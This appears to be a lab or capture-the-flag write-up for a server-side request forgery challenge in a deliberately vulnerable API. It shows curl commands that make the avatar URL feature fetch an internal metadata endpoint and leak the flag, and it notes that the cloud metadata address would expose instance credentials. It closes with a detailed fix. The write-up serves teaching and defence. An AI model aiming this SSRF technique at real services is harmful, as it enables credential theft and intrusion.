# API7: Server Side Request Forgery

**Hint:** The avatar feature fetches a URL for you, from the server. What can the server reach that
you can't? Try `/internal/metadata` from your own machine first.

## Exploit

```bash
curl -s http://127.0.0.1:8000/internal/metadata            # 404 from outside
curl -s -X POST http://127.0.0.1:8000/api/v2/users/me/avatar -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' -d '{"url": "http://127.0.0.1:8000/internal/metadata"}'
```

The server fetches its own internal endpoint, which trusts requests from `127.0.0.1`, and the
`preview` field shows the response with the flag. In a cloud deployment the same request to
`http://169.254.169.254/` would read the instance's credentials.

## Why it works

The server makes the request, so it comes from inside the trust boundary. Echoing the fetched content
back turns a blind SSRF into one that can read responses.

## Fix

`routes/business.py`, `avatar_from_url()`:
- Only `https` URLs.
- The hostname must resolve only to public addresses (`ipaddress.is_global`), which rules out
  loopback, private ranges and link-local metadata addresses.
- Redirects aren't followed, so a public URL can't bounce to an internal one.
- The fetched bytes aren't echoed back.

A production fix should also connect to the address it checked (pinning it), so a DNS answer that
changes between the check and the connection (DNS rebinding) can't get around the rule.
